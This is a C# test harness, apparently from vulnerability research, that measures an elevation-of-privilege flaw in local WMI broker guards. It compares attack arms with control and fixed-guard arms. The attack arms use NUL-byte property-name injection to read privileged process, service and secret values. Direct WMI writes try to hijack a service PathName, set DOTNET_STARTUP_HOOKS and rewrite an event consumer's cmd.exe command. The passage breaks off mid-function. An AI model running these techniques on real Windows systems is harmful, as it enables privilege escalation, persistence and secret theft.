using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Management;
using System.Net.Http;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Text;
using System.Text.Json;
using System.Threading;

namespace Eop976R2.Caller
{
    internal static class Program
    {
        private static string _pub = "";
        private static string _lab = "";
        private static StreamWriter _progress;
        private static readonly HttpClient Http = new HttpClient() { Timeout = TimeSpan.FromMinutes(3) };
        private static readonly JsonSerializerOptions JsonOpts = new JsonSerializerOptions { WriteIndented = true };
        private static string _tokSystem = "";
        private static string _tokSys = "";
        private static string _tokTask = "";
        private static string _tokShare = "";
        private static string _tokEnv = "";
        private static string _tokHook = "";
        private static string _tokSecret = "";
        private static string _tokConsumer = "";
        private static int _svcPid = 0;
        private static int _sysPid = 0;
        private static int _taskPid = 0;
        private static string _member = "Eop976Member";

        private sealed class BrokerRef
        {
            public string Tag;
            public int Port;
        }

        private static int Main(string[] args)
        {
            string outPath = "";
            string brokersArg = "";
            string fixedArg = "";
            for (int i = 0; i < args.Length; i++)
            {
                if (args[i] == "--out" && i + 1 < args.Length) outPath = args[++i];
                else if (args[i] == "--pub" && i + 1 < args.Length) _pub = args[++i];
                else if (args[i] == "--lab" && i + 1 < args.Length) _lab = args[++i];
                else if (args[i] == "--brokers" && i + 1 < args.Length) brokersArg = args[++i];
                else if (args[i] == "--fixed" && i + 1 < args.Length) fixedArg = args[++i];
                else if (args[i] == "--broker-list" && i + 1 < args.Length) brokersArg = args[++i];
                else if (args[i] == "--svcpid" && i + 1 < args.Length) _svcPid = int.Parse(args[++i], CultureInfo.InvariantCulture);
                else if (args[i] == "--syspid" && i + 1 < args.Length) _sysPid = int.Parse(args[++i], CultureInfo.InvariantCulture);
                else if (args[i] == "--taskpid" && i + 1 < args.Length) _taskPid = int.Parse(args[++i], CultureInfo.InvariantCulture);
                else if (args[i] == "--token-system" && i + 1 < args.Length) _tokSystem = args[++i];
                else if (args[i] == "--token-sys" && i + 1 < args.Length) _tokSys = args[++i];
                else if (args[i] == "--token-task" && i + 1 < args.Length) _tokTask = args[++i];
                else if (args[i] == "--token-share" && i + 1 < args.Length) _tokShare = args[++i];
                else if (args[i] == "--token-env" && i + 1 < args.Length) _tokEnv = args[++i];
                else if (args[i] == "--token-hook" && i + 1 < args.Length) _tokHook = args[++i];
                else if (args[i] == "--token-secret" && i + 1 < args.Length) _tokSecret = args[++i];
                else if (args[i] == "--token-consumer" && i + 1 < args.Length) _tokConsumer = args[++i];
                else if (args[i] == "--member" && i + 1 < args.Length) _member = args[++i];
            }
            Directory.CreateDirectory(Path.Combine(_pub, "out"));
            _progress = new StreamWriter(Path.Combine(_pub, "out", "caller-progress.log"), false, new UTF8Encoding(false)) { AutoFlush = true };

            var brokers = ParseBrokers(brokersArg);
            var fixedBrokers = ParseBrokers(fixedArg);

            var root = new Dictionary<string, object>();
            WindowsIdentity wid = WindowsIdentity.GetCurrent();
            WindowsPrincipal wp = new WindowsPrincipal(wid);
            root["identity"] = wid.Name;
            root["isAdmin"] = wp.IsInRole(WindowsBuiltInRole.Administrator);
            root["runtime"] = Environment.Version.ToString();
            root["framework"] = RuntimeInformation.FrameworkDescription;
            root["processArch"] = RuntimeInformation.ProcessArchitecture.ToString();
            root["startedUtc"] = DateTime.UtcNow.ToString("o");
            root["task"] = "EOP-976-R2";
            root["svcpid"] = _svcPid;
            root["syspid"] = _sysPid;
            root["taskpid"] = _taskPid;
            Progress("CALLER_START identity=" + wid.Name + " isAdmin=" + root["isAdmin"] + " runtime=" + root["runtime"] + " svcpid=" + _svcPid + " syspid=" + _sysPid + " taskpid=" + _taskPid);

            root["direct"] = DirectControls();
            Progress("DIRECT_DONE");
            File.WriteAllText(outPath + ".partial", JsonSerializer.Serialize(root, JsonOpts), new UTF8Encoding(false));

            var perRuntime = new Dictionary<string, object>();
            foreach (BrokerRef b in brokers)
            {
                Progress("RUNTIME_START " + b.Tag + " port=" + b.Port);
                try { perRuntime[b.Tag] = RunRuntimeReads(b); }
                catch (Exception e)
                {
                    perRuntime[b.Tag] = new Dictionary<string, object> { { "runtimeError", e.GetType().Name + ": " + e.Message } };
                    Progress("RUNTIME_ERROR " + b.Tag + " " + e.GetType().Name + ": " + e.Message);
                }
                Progress("READS_DONE " + b.Tag);
            }
            root["runtimes"] = perRuntime;
            File.WriteAllText(outPath + ".partial", JsonSerializer.Serialize(root, JsonOpts), new UTF8Encoding(false));

            // All read arms complete before any shared target is modified.
            foreach (BrokerRef b in brokers)
            {
                try
                {
                    if (perRuntime[b.Tag] is Dictionary<string, object> rtDict) RunRuntimeWrites(b, rtDict);
                }
                catch (Exception e)
                {
                    Progress("WRITE_ERROR " + b.Tag + " " + e.GetType().Name + ": " + e.Message);
                }
                Progress("WRITES_DONE " + b.Tag);
            }

            try { root["fixed"] = RunFixedReads(fixedBrokers); }
            catch (Exception e) { root["fixedError"] = e.GetType().Name + ": " + e.Message; Progress("FIXED_ERROR " + e); }
            File.WriteAllText(outPath + ".partial", JsonSerializer.Serialize(root, JsonOpts), new UTF8Encoding(false));

            try { root["consumer"] = RunConsumerRounds(fixedBrokers); }
            catch (Exception e) { root["consumerError"] = e.GetType().Name + ": " + e.Message; Progress("CONSUMER_ERROR " + e); }
            File.WriteAllText(outPath + ".partial", JsonSerializer.Serialize(root, JsonOpts), new UTF8Encoding(false));

            try { root["envhook"] = RunEnvHookRounds(fixedBrokers); }
            catch (Exception e) { root["envhookError"] = e.GetType().Name + ": " + e.Message; Progress("ENVHOOK_ERROR " + e); }

            root["finishedUtc"] = DateTime.UtcNow.ToString("o");
            File.WriteAllText(outPath, JsonSerializer.Serialize(root, JsonOpts), new UTF8Encoding(false));
            Progress("CALLER_DONE out=" + outPath);
            try { _progress.Flush(); _progress.Dispose(); } catch { }
            return 0;
        }

        private static List<BrokerRef> ParseBrokers(string spec)
        {
            var list = new List<BrokerRef>();
            if (string.IsNullOrEmpty(spec)) return list;
            foreach (string part in spec.Split(','))
            {
                string[] kv = part.Split('=');
                if (kv.Length == 2)
                {
                    int port;
                    if (int.TryParse(kv[1], NumberStyles.Integer, CultureInfo.InvariantCulture, out port)) list.Add(new BrokerRef { Tag = kv[0], Port = port });
                }
            }
            return list;
        }

        private static int PortOf(List<BrokerRef> list, string tag)
        {
            foreach (BrokerRef b in list) if (b.Tag == tag) return b.Port;
            return -1;
        }

        private static void Progress(string message)
        {
            try { _progress.WriteLine(DateTime.UtcNow.ToString("o") + " " + message); } catch { }
        }

        private static string Rand8()
        {
            return Guid.NewGuid().ToString("N").Substring(0, 8);
        }

        private static string Trunc(string s, int n)
        {
            if (s == null) return "";
            s = s.Replace("\r", " ").Replace("\n", " ");
            return s.Length > n ? s.Substring(0, n) : s;
        }

        private static bool GetBool(JsonElement e, string name)
        {
            JsonElement v;
            return e.TryGetProperty(name, out v) && v.ValueKind == JsonValueKind.True;
        }

        private static string GetStr(JsonElement e, string name)
        {
            JsonElement v;
            if (e.TryGetProperty(name, out v) && v.ValueKind == JsonValueKind.String) return v.GetString();
            return "";
        }

        private static JsonElement Post(int port, string path, Dictionary<string, object> payload)
        {
            string json = JsonSerializer.Serialize(payload);
            var content = new StringContent(json, Encoding.UTF8, "application/json");
            HttpResponseMessage resp = Http.PostAsync("http://127.0.0.1:" + port + path, content).GetAwaiter().GetResult();
            string text = resp.Content.ReadAsStringAsync().GetAwaiter().GetResult();
            return JsonDocument.Parse(text).RootElement.Clone();
        }

        private static JsonElement Health(int port)
        {
            string text = Http.GetStringAsync("http://127.0.0.1:" + port + "/health").GetAwaiter().GetResult();
            return JsonDocument.Parse(text).RootElement.Clone();
        }

        private static Dictionary<string, object> HealthSummary(int port)
        {
            var h = new Dictionary<string, object>();
            JsonElement health = Health(port);
            h["name"] = GetStr(health, "name");
            h["runtimeVersion"] = GetStr(health, "runtimeVersion");
            h["framework"] = GetStr(health, "framework");
            h["identity"] = GetStr(health, "identity");
            h["isAdmin"] = GetBool(health, "isAdmin");
            h["isSystem"] = GetBool(health, "isSystem");
            h["managementVersion"] = GetStr(health, "managementVersion");
            h["arch"] = GetStr(health, "arch");
            h["fixedGuard"] = GetStr(health, "fixedGuard");
            h["fixedTarget"] = GetStr(health, "fixedTarget");
            return h;
        }

        // ------------------------------------------------------------------
        //  Broker request helpers.
        // ------------------------------------------------------------------

        private static Dictionary<string, object> ReadOnce(int port, string guard, string target, string prop, string api)
        {
            var d = new Dictionary<string, object>();
            var payload = new Dictionary<string, object>
            {
                { "guard", guard }, { "target", target }, { "api", api }, { "property", prop }
            };
            JsonElement r = Post(port, "/read", payload);
            bool rootOk = GetBool(r, "ok");
            d["rootOk"] = rootOk;
            d["guardPassed"] = false;
            d["readOk"] = false;
            d["value"] = "";
            d["error"] = GetStr(r, "error");
            if (!rootOk) return d;
            JsonElement results;
            if (r.TryGetProperty("results", out results) && results.ValueKind == JsonValueKind.Array && results.GetArrayLength() > 0)
            {
                JsonElement e = results[0];
                d["guardPassed"] = GetBool(e, "guardPassed");
                d["readOk"] = GetBool(e, "ok");
                d["value"] = GetStr(e, "value");
                d["error"] = GetStr(e, "error");
                d["valueLength"] = e.TryGetProperty("valueLength", out JsonElement vl) && vl.ValueKind == JsonValueKind.Number ? vl.GetInt32() : -1;
            }
            return d;
        }

        private static Dictionary<string, object> Probe(int port, string guard, string target, string prop, string api, int rounds, string marker)
        {
            int guardPassed = 0, denied = 0, readOk = 0, markerSeen = 0, errors = 0;
            string sample = "";
            for (int i = 0; i < rounds; i++)
            {
                try
                {
                    Dictionary<string, object> d = ReadOnce(port, guard, target, prop, api);
                    bool gp = (bool)d["guardPassed"];
                    if (gp) guardPassed++; else denied++;
                    if (gp)
                    {
                        if ((bool)d["readOk"])
                        {
                            readOk++;
                            string val = (string)d["value"] ?? "";
                            if (marker != null && val.Contains(marker)) markerSeen++;
                            if (sample.Length == 0) sample = Trunc(val, 240);
                        }
                        else
                        {
                            errors++;
                            if (sample.Length == 0) sample = "ERR " + (string)d["error"];
                        }
                    }
                }
                catch (Exception e)
                {
                    errors++;
                    if (sample.Length == 0) sample = "RPC_ERROR " + e.GetType().Name + ": " + e.Message;
                }
            }
            return new Dictionary<string, object>
            {
                { "rounds", rounds }, { "guardPassed", guardPassed }, { "denied", denied }, { "readOk", readOk },
                { "markerSeen", markerSeen }, { "errors", errors }, { "sample", sample }
            };
        }

        private static Dictionary<string, object> ProbeMulti(int port, string guard, string target, string[] props, int rounds, string marker)
        {
            int guardAllPassed = 0, allReadOk = 0, markerSeen = 0, denied = 0, errors = 0;
            string sample = "";
            for (int i = 0; i < rounds; i++)
            {
                try
                {
                    var payload = new Dictionary<string, object>
                    {
                        { "guard", guard }, { "target", target }, { "api", "getpropertyvalue" }, { "properties", props }
                    };
                    JsonElement r = Post(port, "/read", payload);
                    bool rootOk = GetBool(r, "ok");
                    if (!rootOk) { errors++; if (sample.Length == 0) sample = "ERR " + GetStr(r, "error"); continue; }
                    JsonElement results;
                    if (!r.TryGetProperty("results", out results) || results.ValueKind != JsonValueKind.Array) { errors++; continue; }
                    int count = results.GetArrayLength();
                    bool allGuard = count == props.Length;
                    bool allOk = count == props.Length;
                    bool sawMarker = false;
                    for (int j = 0; j < count; j++)
                    {
                        JsonElement e = results[j];
                        if (!GetBool(e, "guardPassed")) allGuard = false;
                        if (!GetBool(e, "ok")) allOk = false;
                        string v = GetStr(e, "value");
                        if (marker != null && v.Contains(marker)) sawMarker = true;
                        if (sample.Length == 0 && v.Length > 0) sample = Trunc(v, 200);
                    }
                    if (allGuard) guardAllPassed++; else denied++;
                    if (allOk) allReadOk++;
                    if (sawMarker) markerSeen++;
                }
                catch (Exception e)
                {
                    errors++;
                    if (sample.Length == 0) sample = "RPC_ERROR " + e.GetType().Name + ": " + e.Message;
                }
            }
            return new Dictionary<string, object>
            {
                { "rounds", rounds }, { "guardAllPassed", guardAllPassed }, { "allReadOk", allReadOk },
                { "markerSeen", markerSeen }, { "denied", denied }, { "errors", errors }, { "sample", sample }
            };
        }

        private static Dictionary<string, object> WriteOnce(int port, string guard, string target, string prop, string value, string api)
        {
            var d = new Dictionary<string, object>();
            var payload = new Dictionary<string, object>
            {
                { "guard", guard }, { "target", target }, { "api", api }, { "property", prop }, { "value", value }
            };
            JsonElement r = Post(port, "/write", payload);
            d["ok"] = GetBool(r, "ok");
            d["guardPassed"] = GetBool(r, "guardPassed");
            d["set"] = GetBool(r, "set");
            d["put"] = GetBool(r, "put");
            d["error"] = GetStr(r, "error");
            d["readBack"] = GetStr(r, "readBack");
            return d;
        }

        // ------------------------------------------------------------------
        //  Direct WMI helpers used by the Users-only caller (no broker, no guard).
        // ------------------------------------------------------------------

        private static ManagementObject ResolveDirect(string target)
        {
            switch (target)
            {
                case "svcproc":
                    {
                        var mo = new ManagementObject(new ManagementPath("Win32_Process.Handle=\"" + _svcPid.ToString(CultureInfo.InvariantCulture) + "\""));
                        mo.Get();
                        return mo;
                    }
                case "sysproc":
                    {
                        var mo = new ManagementObject(new ManagementPath("Win32_Process.Handle=\"" + _sysPid.ToString(CultureInfo.InvariantCulture) + "\""));
                        mo.Get();
                        return mo;
                    }
                case "taskproc":
                case "adminproc":
                    {
                        var mo = new ManagementObject(new ManagementPath("Win32_Process.Handle=\"" + _taskPid.ToString(CultureInfo.InvariantCulture) + "\""));
                        mo.Get();
                        return mo;
                    }
                case "service":
                    {
                        var mo = new ManagementObject(new ManagementPath("Win32_Service.Name=\"Eop976Svc\""));
                        mo.Get();
                        return mo;
                    }
                case "share":
                    {
                        var mo = new ManagementObject(new ManagementPath("Win32_Share.Name=\"Eop976Share\""));
                        mo.Get();
                        return mo;
                    }
                case "env":
                    {
                        using (var s = new ManagementObjectSearcher("SELECT * FROM Win32_Environment WHERE Name='EOP976_ENV'"))
                        {
                            foreach (ManagementObject o in s.Get()) return o;
                        }
                        throw new Exception("env_not_found");
                    }
                case "envhook":
                    {
                        using (var s = new ManagementObjectSearcher("SELECT * FROM Win32_Environment WHERE Name='DOTNET_STARTUP_HOOKS'"))
                        {
                            foreach (ManagementObject o in s.Get()) return o;
                        }
                        throw new Exception("envhook_not_found");
                    }
                case "envsecret":
                    {
                        using (var s = new ManagementObjectSearcher("SELECT * FROM Win32_Environment WHERE Name='EOP976_USERSECRET'"))
                        {
                            foreach (ManagementObject o in s.Get()) return o;
                        }
                        throw new Exception("envsecret_not_found");
                    }
                case "consumer":
                    {
                        var scope = new ManagementScope(@"\\.\root\subscription");
                        scope.Connect();
                        var mo = new ManagementObject(scope, new ManagementPath("CommandLineEventConsumer.Name=\"Eop976Consumer\""), null);
                        mo.Get();
                        return mo;
                    }
                case "systemdriver":
                    {
                        var mo = new ManagementObject(new ManagementPath("Win32_SystemDriver.Name=\"Null\""));
                        mo.Get();
                        return mo;
                    }
                case "networkadapter":
                    {
                        using (var s = new ManagementObjectSearcher("SELECT * FROM Win32_NetworkAdapterConfiguration WHERE IPEnabled=True"))
                        {
                            foreach (ManagementObject o in s.Get()) return o;
                        }
                        throw new Exception("networkadapter_not_found");
                    }
                default:
                    throw new Exception("unknown_target");
            }
        }

        private static string DirectRead(string target, string prop, out bool threw, out string error)
        {
            threw = false;
            error = "";
            try
            {
                using (ManagementObject mo = ResolveDirect(target))
                {
                    object v = mo.GetPropertyValue(prop);
                    return AsString(v);
                }
            }
            catch (Exception e)
            {
                threw = true;
                error = e.GetType().Name + ": " + e.Message;
                return "";
            }
        }

        private static bool DirectWrite(string target, string prop, string value, out string error)
        {
            error = "";
            try
            {
                using (ManagementObject mo = ResolveDirect(target))
                {
                    mo.SetPropertyValue(prop, value);
                    mo.Put();
                    return true;
                }
            }
            catch (Exception e)
            {
                error = e.GetType().Name + ": " + e.Message;
                return false;
            }
        }

        private static string DirectCreateProcess(string cmd, out bool threw, out string error)
        {
            threw = false;
            error = "";
            try
            {
                using (var mc = new ManagementClass(new ManagementPath("Win32_Process")))
                {
                    ManagementBaseObject inP = mc.GetMethodParameters("Create");
                    inP["CommandLine"] = cmd;
                    ManagementBaseObject outP = mc.InvokeMethod("Create", inP, null);
                    object rv = null;
                    try { rv = outP["ReturnValue"]; } catch { }
                    return rv == null ? "" : Convert.ToString(rv, CultureInfo.InvariantCulture);
                }
            }
            catch (Exception e)
            {
                threw = true;
                error = e.GetType().Name + ": " + e.Message;
                return "";
            }
        }

        private static string AsString(object v)
        {
            if (v == null) return "";
            if (v is string) return (string)v;
            if (v is Array) return string.Join(",", ((Array)v).Cast<object>().Select(x => Convert.ToString(x, CultureInfo.InvariantCulture)));
            return Convert.ToString(v, CultureInfo.InvariantCulture);
        }

        private static Dictionary<string, object> DirectControls()
        {
            var d = new Dictionary<string, object>();

            foreach (string kind in new[] { "system-only", "admin-only" })
            {
                string path = Path.Combine(_lab, kind, "canary.txt");
                int denied = 0, read = 0;
                string err = "";
                for (int i = 0; i < 10; i++)
                {
                    try
                    {
                        string txt = File.ReadAllText(path);
                        if (txt.Length >= 0) read++;
                    }
                    catch (Exception e) { denied++; if (err.Length == 0) err = e.GetType().Name + ": " + e.Message; }
                }
                d["file_read_" + kind] = new Dictionary<string, object> { { "rounds", 10 }, { "denied", denied }, { "succeeded", read }, { "firstError", err } };
            }

            var readArms = new[]
            {
                Tuple.Create("svcproc", "CommandLine", _tokSystem),
                Tuple.Create("sysproc", "CommandLine", _tokSys),
                Tuple.Create("taskproc", "CommandLine", _tokTask),
                Tuple.Create("service", "PathName", _tokSystem),
                Tuple.Create("env", "VariableValue", _tokEnv),
                Tuple.Create("envhook", "VariableValue", _tokHook),
                Tuple.Create("envsecret", "VariableValue", _tokSecret),
                Tuple.Create("consumer", "CommandLineTemplate", "EOP976_BENIGN_CONSUMER"),
                Tuple.Create("systemdriver", "PathName", ""),
                Tuple.Create("networkadapter", "MACAddress", "")
            };
            foreach (var arm in readArms)
            {
                int ok = 0, marker = 0, threw = 0;
                string err = "", sample = "";
                for (int i = 0; i < 10; i++)
                {
                    string v = DirectRead(arm.Item1, arm.Item2, out bool t, out string e);
                    if (t) { threw++; if (err.Length == 0) err = e; }
                    else { ok++; if (arm.Item3.Length > 0 && v.Contains(arm.Item3)) marker++; if (sample.Length == 0) sample = Trunc(v, 220); }
                }
                d["direct_read_" + arm.Item1 + "_" + arm.Item2] = new Dictionary<string, object>
                {
                    { "rounds", 10 }, { "ok", ok }, { "threw", threw }, { "markerSeen", marker }, { "firstError", err }, { "sample", sample }
                };
            }

            var writeArms = new List<Tuple<string, string, string, string>>();
            writeArms.Add(Tuple.Create("env", "VariableValue", "EOP976_DIRECT_ENV_ATTACK_" + Rand8(), "env_variablevalue"));
            writeArms.Add(Tuple.Create("envhook", "VariableValue", "EOP976_DIRECT_HOOK_ATTACK_" + Rand8(), "envhook_variablevalue"));
            writeArms.Add(Tuple.Create("service", "Description", "EOP976_DIRECT_DESC_ATTACK_" + Rand8(), "service_description"));
            writeArms.Add(Tuple.Create("service", "StartMode", "Disabled", "service_startmode"));
            writeArms.Add(Tuple.Create("service", "PathName", "C:\\EOP976R2\\direct-hijack.exe", "service_pathname"));
            writeArms.Add(Tuple.Create("share", "Description", "EOP976_DIRECT_SHARE_ATTACK_" + Rand8(), "share_description"));
            writeArms.Add(Tuple.Create("systemdriver", "PathName", "C:\\EOP976R2\\direct-driver.sys", "systemdriver_pathname"));
            writeArms.Add(Tuple.Create("consumer", "CommandLineTemplate", "cmd.exe /c echo EOP976_DIRECT_CONSUMER > C:\\EOP976R2\\direct-consumer.txt", "consumer_commandlinetemplate"));
            foreach (var arm in writeArms)
            {
                int ok = 0, denied = 0, changed = 0;
                string err = "";
                for (int i = 0; i < 3; i++)
                {
                    bool w = DirectWrite(arm.Item1, arm.Item2, arm.Item3, out string e);
                    if (w) ok++; else { denied++; if (err.Length == 0) err = e; }
                    string after = DirectRead(arm.Item1, arm.Item2, out bool t2, out string e2);
                    if (!t2 && after == arm.Item3) changed++;
                }
                d["direct_write_" + arm.Item4] = new Dictionary<string, object> { { "rounds", 3 }, { "denied", denied }, { "succeeded", ok }, { "persistedChanged", changed }, { "firstError", err } };
            }

            int procRv0 = 0, procSystem = 0, procSelf = 0, procNone = 0, procThrew = 0;
            string procSample = "";
            for (int i = 0; i < 10; i++)
            {
                string file = Path.Combine(_pub, "out", "direct-process-" + i + ".txt");
                try { if (File.Exists(file)) File.Delete(file); } catch { }
                string cmd = "cmd.exe /c (whoami & echo EOP976_DIRECT_" + Rand8() + ") > \"" + file + "\"";
                string rv = DirectCreateProcess(cmd, out bool t, out string e);
                if (t) procThrew++;
                if (rv == "0") procRv0++;
                string content = WaitRead(file, 4000);
                if (content.Length == 0) procNone++;
                else if (content.IndexOf("nt authority\\system", StringComparison.OrdinalIgnoreCase) >= 0) procSystem++;
                else procSelf++;
                if (procSample.Length == 0) procSample = Trunc(content, 180);
                try { if (File.Exists(file)) File.Delete(file); } catch { }
            }
            d["direct_process_create"] = new Dictionary<string, object>
            {
                { "rounds", 10 }, { "rv0", procRv0 }, { "systemMarker", procSystem }, { "selfMarker", procSelf },
                { "noMarker", procNone }, { "threw", procThrew }, { "sample", procSample }
            };
            return d;
        }

        // ------------------------------------------------------------------
        //  Broker attack + control arms, per runtime.
        // ------------------------------------------------------------------

        private static Dictionary<string, object> RunRuntimeReads(BrokerRef b)
        {
            var rt = new Dictionary<string, object>();
            rt["health"] = HealthSummary(b.Port);
            Progress("HEALTH " + b.Tag + " fw=" + rt["health"] + " identity=" + ((Dictionary<string, object>)rt["health"])["identity"]);

            var core = new Dictionary<string, object>();
            core["attack20"] = Probe(b.Port, "suffix", "svcproc", "CommandLine\0Name", "getpropertyvalue", 20, _tokSystem);
            core["allowed20"] = Probe(b.Port, "suffix", "svcproc", "Name", "getpropertyvalue", 20, null);
            core["plain20"] = Probe(b.Port, "suffix", "svcproc", "CommandLine", "getpropertyvalue", 20, null);
            core["fixed20"] = Probe(b.Port, "fixed", "svcproc", "CommandLine\0Name", "getpropertyvalue", 20, null);
            core["baseline_unguarded20"] = Probe(b.Port, "none", "svcproc", "CommandLine", "getpropertyvalue", 20, _tokSystem);
            rt["core"] = core;
            Progress("CORE_DONE " + b.Tag);

            var processes = new Dictionary<string, object>();
            processes["sysproc_attack10"] = Probe(b.Port, "denylist", "sysproc", "CommandLine\0Name", "getpropertyvalue", 10, _tokSys);
            processes["sysproc_allowed10"] = Probe(b.Port, "denylist", "sysproc", "Name", "getpropertyvalue", 10, null);
            processes["sysproc_plain10"] = Probe(b.Port, "denylist", "sysproc", "CommandLine", "getpropertyvalue", 10, null);
            processes["sysproc_fixed10"] = Probe(b.Port, "fixed", "sysproc", "CommandLine\0Name", "getpropertyvalue", 10, null);
            processes["sysproc_baseline10"] = Probe(b.Port, "none", "sysproc", "CommandLine", "getpropertyvalue", 10, _tokSys);
            processes["taskproc_attack10"] = Probe(b.Port, "denylist", "taskproc", "CommandLine\0Name", "getpropertyvalue", 10, _tokTask);
            processes["taskproc_allowed10"] = Probe(b.Port, "denylist", "taskproc", "Name", "getpropertyvalue", 10, null);
            processes["taskproc_plain10"] = Probe(b.Port, "denylist", "taskproc", "CommandLine", "getpropertyvalue", 10, null);
            processes["taskproc_fixed10"] = Probe(b.Port, "fixed", "taskproc", "CommandLine\0Name", "getpropertyvalue", 10, null);
            processes["taskproc_baseline10"] = Probe(b.Port, "none", "taskproc", "CommandLine", "getpropertyvalue", 10, _tokTask);
            rt["processes"] = processes;
            Progress("PROCS_DONE " + b.Tag);

            var shapes = new Dictionary<string, object>();
            foreach (string shape in new[] { "suffix", "allowlist", "regex", "caseinsensitive", "trim", "split", "denylist", "contains" })
            {
                string attackProp;
                switch (shape)
                {
                    case "caseinsensitive": attackProp = "CommandLine\0name"; break;
                    case "trim": attackProp = "CommandLine\0Name "; break;
                    case "split": attackProp = "CommandLine\0.Name"; break;
                    default: attackProp = "CommandLine\0Name"; break;
                }
                var sh = new Dictionary<string, object>();
                sh["attack10"] = Probe(b.Port, shape, "svcproc", attackProp, "getpropertyvalue", 10, _tokSystem);
                sh["allowed10"] = Probe(b.Port, shape, "svcproc", "Name", "getpropertyvalue", 10, null);
                sh["plain10"] = Probe(b.Port, shape, "svcproc", "CommandLine", "getpropertyvalue", 10, null);
                sh["fixed10"] = Probe(b.Port, "fixed", "svcproc", attackProp, "getpropertyvalue", 10, null);
                shapes[shape] = sh;
            }
            rt["guard_shapes_10_each"] = shapes;

            var safe = new Dictionary<string, object>();
            foreach (string shape in new[] { "charset", "prefixdeny", "exact" })
            {
                var sh = new Dictionary<string, object>();
                sh["attack10"] = Probe(b.Port, shape, "svcproc", "CommandLine\0Name", "getpropertyvalue", 10, null);
                sh["allowed10"] = Probe(b.Port, shape, "svcproc", "Name", "getpropertyvalue", 10, null);
                safe[shape] = sh;
            }
            rt["safe_guard_shapes_10_each"] = safe;
            Progress("SHAPES_DONE " + b.Tag);

            var placements = new Dictionary<string, object>();
            var placementProps = new Dictionary<string, string>
            {
                { "between", "CommandLine\0Name" },
                { "double_nul", "CommandLine\0\0Name" },
                { "multi_nul", "CommandLine\0X\0Name" },
                { "quad_nul", "CommandLine\0\0\0Name" },
                { "leading_nul", "\0Name" },
                { "mid_prefix", "Comman\0dLine\0Name" },
                { "trailing_nul", "CommandLine\0Name\0" },
                { "space_before_nul", "CommandLine \0Name" },
                { "display_suffix", "CommandLine\0DisplayName" }
            };
            foreach (KeyValuePair<string, string> kv in placementProps)
                placements[kv.Key] = Probe(b.Port, "suffix", "svcproc", kv.Value, "getpropertyvalue", 10, _tokSystem);
            rt["nul_placements_suffix_10_each"] = placements;

            var denyPlacements = new Dictionary<string, object>();
            var denyProps = new Dictionary<string, string>
            {
                { "between", "CommandLine\0Name" },
                { "trailing_nul", "CommandLine\0" },
                { "extra_after_nul", "CommandLine\0X" },
                { "double_trailing", "CommandLine\0\0X" },
                { "leading_nul", "\0CommandLine" },
                { "mid_prefix", "Comman\0dLine" },
                { "space_only", "CommandLine " }
            };
            foreach (KeyValuePair<string, string> kv in denyProps)
                denyPlacements[kv.Key] = Probe(b.Port, "denylist", "svcproc", kv.Value, "getpropertyvalue", 10, _tokSystem);
            rt["nul_placements_denylist_10_each"] = denyPlacements;
            Progress("PLACEMENTS_DONE " + b.Tag);

            var multi = new Dictionary<string, object>();
            multi["name_plus_attack"] = ProbeMulti(b.Port, "suffix", "svcproc", new[] { "Name", "CommandLine\0Name" }, 10, _tokSystem);
            multi["name_attack_execpath"] = ProbeMulti(b.Port, "suffix", "svcproc", new[] { "Name", "CommandLine\0Name", "ExecutablePath\0Name" }, 10, _tokSystem);
            multi["two_attacks"] = ProbeMulti(b.Port, "suffix", "svcproc", new[] { "CommandLine\0Name", "ExecutablePath\0Name" }, 10, _tokSystem);
            multi["allowed_only"] = ProbeMulti(b.Port, "suffix", "svcproc", new[] { "Name" }, 10, null);
            rt["multiple_properties_10_each"] = multi;

            var classes = new Dictionary<string, object>();
            classes["service_pathname"] = Probe(b.Port, "suffixDisplayName", "service", "PathName\0DisplayName", "getpropertyvalue", 10, _tokSystem);
            classes["service_startname"] = Probe(b.Port, "suffixDisplayName", "service", "StartName\0DisplayName", "getpropertyvalue", 10, null);
            classes["service_allowed_displayname"] = Probe(b.Port, "suffixDisplayName", "service", "DisplayName", "getpropertyvalue", 10, null);
            classes["service_plain_pathname"] = Probe(b.Port, "suffixDisplayName", "service", "PathName", "getpropertyvalue", 10, null);
            classes["service_fixed_pathname"] = Probe(b.Port, "fixed", "service", "PathName\0DisplayName", "getpropertyvalue", 10, null);
            classes["systemdriver_pathname"] = Probe(b.Port, "suffixDisplayName", "systemdriver", "PathName\0DisplayName", "getpropertyvalue", 10, null);
            classes["systemdriver_allowed_displayname"] = Probe(b.Port, "suffixDisplayName", "systemdriver", "DisplayName", "getpropertyvalue", 10, null);
            classes["systemdriver_plain_pathname"] = Probe(b.Port, "suffixDisplayName", "systemdriver", "PathName", "getpropertyvalue", 10, null);
            classes["share_path"] = Probe(b.Port, "suffix", "share", "Path\0Name", "getpropertyvalue", 10, _tokShare);
            classes["share_allowed_name"] = Probe(b.Port, "suffix", "share", "Name", "getpropertyvalue", 10, null);
            classes["share_plain_path"] = Probe(b.Port, "suffix", "share", "Path", "getpropertyvalue", 10, null);
            classes["env_variablevalue"] = Probe(b.Port, "suffix", "env", "VariableValue\0Name", "getpropertyvalue", 10, _tokEnv);
            classes["env_allowed_name"] = Probe(b.Port, "suffix", "env", "Name", "getpropertyvalue", 10, null);
            classes["env_plain_variablevalue"] = Probe(b.Port, "suffix", "env", "VariableValue", "getpropertyvalue", 10, null);
            classes["envhook_variablevalue"] = Probe(b.Port, "denylist", "envhook", "VariableValue\0Name", "getpropertyvalue", 10, _tokHook);
            classes["envhook_allowed_name"] = Probe(b.Port, "denylist", "envhook", "Name", "getpropertyvalue", 10, null);
            classes["envhook_plain_variablevalue"] = Probe(b.Port, "denylist", "envhook", "VariableValue", "getpropertyvalue", 10, null);
            classes["envsecret_variablevalue"] = Probe(b.Port, "denylist", "envsecret", "VariableValue\0Name", "getpropertyvalue", 10, _tokSecret);
            classes["envsecret_allowed_name"] = Probe(b.Port, "denylist", "envsecret", "Name", "getpropertyvalue", 10, null);
            classes["envsecret_plain_variablevalue"] = Probe(b.Port, "denylist", "envsecret", "VariableValue", "getpropertyvalue", 10, null);
            classes["consumer_commandlinetemplate"] = Probe(b.Port, "denylist", "consumer", "CommandLineTemplate\0Name", "getpropertyvalue", 10, "EOP976_BENIGN_CONSUMER");
            classes["consumer_allowed_name"] = Probe(b.Port, "denylist", "consumer", "Name", "getpropertyvalue", 10, null);
            classes["consumer_plain_commandlinetemplate"] = Probe(b.Port, "denylist", "consumer", "CommandLineTemplate", "getpropertyvalue", 10, null);
